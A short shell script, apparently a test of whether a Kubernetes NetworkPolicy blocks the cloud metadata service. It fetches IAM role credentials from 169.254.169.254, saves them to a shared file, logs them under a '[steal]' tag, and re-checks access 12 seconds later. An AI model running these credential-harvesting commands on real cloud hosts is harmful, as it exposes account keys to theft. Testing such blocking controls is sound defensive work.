U=http://169.254.169.254
R=$(curl -s -m 1 $U/latest/meta-data/iam/security-credentials/ | head -c 80)
curl -s -m 1 $U/latest/meta-data/iam/security-credentials/$R > /shared/c.json
echo "[steal] t0 role=$R saved-bytes=$(wc -c < /shared/c.json) has-AccessKeyId=$(grep -c AccessKeyId /shared/c.json)"
sleep 12
echo "[steal] t+12s imds now http=$(curl -s -m 2 -o /dev/null -w '%{http_code}' $U/latest/meta-data/) (000 = blocked by NetworkPolicy)"
